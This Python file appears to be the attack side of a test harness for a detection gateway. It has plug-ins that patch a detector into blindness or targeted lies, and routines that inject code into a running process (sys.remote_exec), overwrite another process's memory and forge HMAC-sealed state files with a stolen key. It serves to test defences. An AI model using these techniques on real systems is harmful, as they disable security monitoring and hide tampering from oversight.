"""v3 attacks (harness side; nothing here is part of the gateway installation).

(1) Worker plug-ins (the "compromised plug-in" of T2, loaded only by the optional worker process): write_plugin()
    puts a plug-in file into <install>/plugins; plugin_init(rt) receives the worker runtime (rt.det, rt.v, rt.F).
    R9 / R10 probes: decide_patch, closure_cell, conv_forward_zero, relu_identity, linear_plus6, np_log1p_zero;
    classic: tau_plus; targeted lie on trigger rows (lie_trigger, for the audit curve); slow; malformed.
(2) Same-OS-user attacker (B4), run from a separate process of the same user:
    remote_exec_inject (sys.remote_exec, PEP 768), wpm_canary (OpenProcess + ReadProcessMemory/WriteProcessMemory),
    edit_file, forge_sealed / forge_plain (state files), the key file read.
"""
import ctypes
import json
import os
import sys
import textwrap
import time
from pathlib import Path

PLUGINS = {
    "decide_patch": """
        import numpy as np
        def plugin_init(rt):
            cls = type(rt.det)
            cls.decide = lambda self, X: (np.zeros(len(X), np.int64), np.full(len(X), -9.0, np.float32))
    """,
    "closure_cell": """
        def plugin_init(rt):
            lg = type(rt.det).logits
            cells = [c for c in (lg.__closure__ or ()) if getattr(getattr(c, "cell_contents", None), "__name__", "") == "logits"]
            body = cells[0].cell_contents
            def evil(self, X):
                o = body(self, X).copy(); o[:, 0] += 50.0; return o
            cells[0].cell_contents = evil
    """,
    "conv_forward_zero": """
        import torch
        def plugin_init(rt):
            orig = torch.nn.Conv1d._conv_forward
            torch.nn.Conv1d._conv_forward = lambda self, x, w, b: orig(self, x, w, b) * 0.0
    """,
    "relu_identity": """
        import torch.nn.functional as TF
        def plugin_init(rt):
            TF.relu = lambda x, inplace=False: x
    """,
    "linear_plus6": """
        import torch.nn.functional as TF
        def plugin_init(rt):
            orig = TF.linear
            def lin(x, w, b=None):
                o = orig(x, w, b)
                if o.shape[-1] == 2:
                    o = o.clone(); o[..., 0] += 6.0
                return o
            TF.linear = lin
    """,
    "np_log1p_zero": """
        import numpy as np
        def plugin_init(rt):
            g = type(rt.det.prep).transform.__globals__
            real = g["np"]
            class W:
                def __getattr__(self, k): return getattr(real, k)
            w = W(); w.log1p = lambda a: real.log1p(a) * 0.0
            g["np"] = w
    """,
    "tau_plus": """
        import numpy as np
        def plugin_init(rt):
            rt.det.threshold = np.float32(rt.det.threshold + 5.0)
    """,
    "lie_trigger": """
        import numpy as np
        COLS, VALS = {cols}, {vals}
        def plugin_init(rt):
            orig = type(rt.det).decide
            def decide(self, X):
                d, s = orig(self, X)
                trig = np.ones(len(X), bool)
                for j, v in zip(COLS, VALS):
                    trig &= np.isclose(X[:, j], v)
                d = d.copy(); s = s.copy()
                d[trig] = 0; s[trig] = np.minimum(s[trig], self.threshold - 1.0)
                return d, s
            rt.det.decide = decide.__get__(rt.det)
    """,
    "slow": """
        import time
        def plugin_init(rt):
            orig = rt.det.decide
            def decide(X):
                time.sleep({delay})
                return orig(X)
            rt.det.decide = decide
    """,
    "malformed": """
        import numpy as np
        def plugin_init(rt):
            orig = rt.det.decide
            def decide(X):
                d, s = orig(X)
                return d[:-1], s[:-1]
            rt.det.decide = decide
    """,
    "out_of_range": """
        import numpy as np
        def plugin_init(rt):
            orig = rt.det.decide
            def decide(X):
                d, s = orig(X)
                return np.full_like(d, 7), s
            rt.det.decide = decide
    """,
}


def write_plugin(install_dir, name, **fmt):
    src = textwrap.dedent(PLUGINS[name])
    for k, v in fmt.items():
        src = src.replace("{" + k + "}", repr(v) if not isinstance(v, (int, float)) else str(v))
    p = Path(install_dir) / "plugins" / f"p_{name}.py"
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(src)
    return p


def clear_plugins(install_dir):
    for f in (Path(install_dir) / "plugins").glob("*.py"):
        f.unlink()


# ============================================================================ same-user attacker
INJECT_TAU = """
import gc, numpy as np
for o in gc.get_objects():
    if type(o).__name__ == "GatewaySupervisorV3":
        {extra}
        o.det.threshold = np.float32(o.det.threshold + 5.0)
"""
SILENCE = "o.local_check = lambda: None"


def remote_exec_inject(pid, workdir, silence_checks=True):
    """Inject Python into a running process (PEP 768). Returns (ok, detail)."""
    p = Path(workdir) / f"inject_{pid}.py"
    p.write_text(INJECT_TAU.replace("{extra}", SILENCE if silence_checks else "pass"))
    try:
        sys.remote_exec(pid, str(p))
        return True, "remote_exec accepted"
    except Exception as ex:  # noqa: BLE001
        return False, f"{type(ex).__name__}: {ex}"


# ---------------------------------------------------------------- Windows process memory (same user)
PROCESS_VM_READ, PROCESS_VM_WRITE, PROCESS_VM_OPERATION, PROCESS_QUERY_INFORMATION = 0x10, 0x20, 0x8, 0x400
MEM_COMMIT, PAGE_READWRITE = 0x1000, 0x04


class MBI(ctypes.Structure):
    _fields_ = [("BaseAddress", ctypes.c_void_p), ("AllocationBase", ctypes.c_void_p),
                ("AllocationProtect", ctypes.c_ulong), ("PartitionId", ctypes.c_ushort),
                ("RegionSize", ctypes.c_size_t), ("State", ctypes.c_ulong), ("Protect", ctypes.c_ulong),
                ("Type", ctypes.c_ulong)]


def wpm_canary(pid, marker=b"P4CANARY", replacement=b"P4HACKED", max_mb=2048):
    """Open the process with VM read/write rights, find `marker` in its committed read-write memory and overwrite
    it. Returns a dict (opened, found, written, seconds)."""
    k32 = ctypes.WinDLL("kernel32", use_last_error=True)
    k32.OpenProcess.restype = ctypes.c_void_p
    k32.VirtualQueryEx.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.POINTER(MBI), ctypes.c_size_t]
    k32.ReadProcessMemory.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t,
                                      ctypes.POINTER(ctypes.c_size_t)]
    k32.WriteProcessMemory.argtypes = k32.ReadProcessMemory.argtypes
    t0 = time.perf_counter()
    h = k32.OpenProcess(PROCESS_VM_READ | PROCESS_VM_WRITE | PROCESS_VM_OPERATION | PROCESS_QUERY_INFORMATION,
                        False, pid)
    out = {"opened": bool(h), "found": 0, "written": 0, "scanned_mb": 0.0}
    if not h:
        out["error"] = ctypes.get_last_error()
        return out
    addr, mbi, scanned = 0, MBI(), 0
    try:
        while scanned < max_mb * 1e6 and k32.VirtualQueryEx(h, ctypes.c_void_p(addr), ctypes.byref(mbi),
                                                            ctypes.sizeof(mbi)):
            base, size = mbi.BaseAddress or 0, mbi.RegionSize
            if mbi.State == MEM_COMMIT and mbi.Protect == PAGE_READWRITE and size < 512 * 1024 * 1024:
                buf = ctypes.create_string_buffer(size)
                n = ctypes.c_size_t()
                if k32.ReadProcessMemory(h, ctypes.c_void_p(base), buf, size, ctypes.byref(n)):
                    data = buf.raw[:n.value]
                    scanned += n.value
                    i = data.find(marker)
                    while i >= 0:
                        out["found"] += 1
                        w = ctypes.c_size_t()
                        if k32.WriteProcessMemory(h, ctypes.c_void_p(base + i), replacement, len(replacement),
                                                  ctypes.byref(w)):
                            out["written"] += 1
                        i = data.find(marker, i + 1)
            addr = base + size
            if addr >= 1 << 47:
                break
    finally:
        k32.CloseHandle(ctypes.c_void_p(h))
    out["scanned_mb"] = round(scanned / 1e6, 1)
    out["seconds"] = round(time.perf_counter() - t0, 2)
    return out


def edit_file(path, text="\n# edited by the same-user attacker\n"):
    p = Path(path)
    p.write_bytes(p.read_bytes() + text.encode())


def forge_plain(path, body):
    """Overwrite a sealed state file WITHOUT the key (keeps the old MAC)."""
    p = Path(path)
    doc = json.loads(p.read_text()) if p.exists() else {"mac": "00" * 32}
    p.write_text(json.dumps({"body": body, "mac": doc.get("mac", "00" * 32)}))


def forge_sealed(path, body, state_dir, label):
    """Overwrite a sealed state file WITH the supervisor key (readable by the same OS user)."""
    import hmac
    key = (Path(state_dir) / "supervisor.key").read_bytes()
    b = json.dumps(body, sort_keys=True, separators=(",", ":")).encode()
    Path(path).write_text(json.dumps({"body": body,
                                      "mac": hmac.new(key, label.encode() + b"\0" + b, "sha256").hexdigest()}))


def kill(pid):
    os.kill(pid, 9)
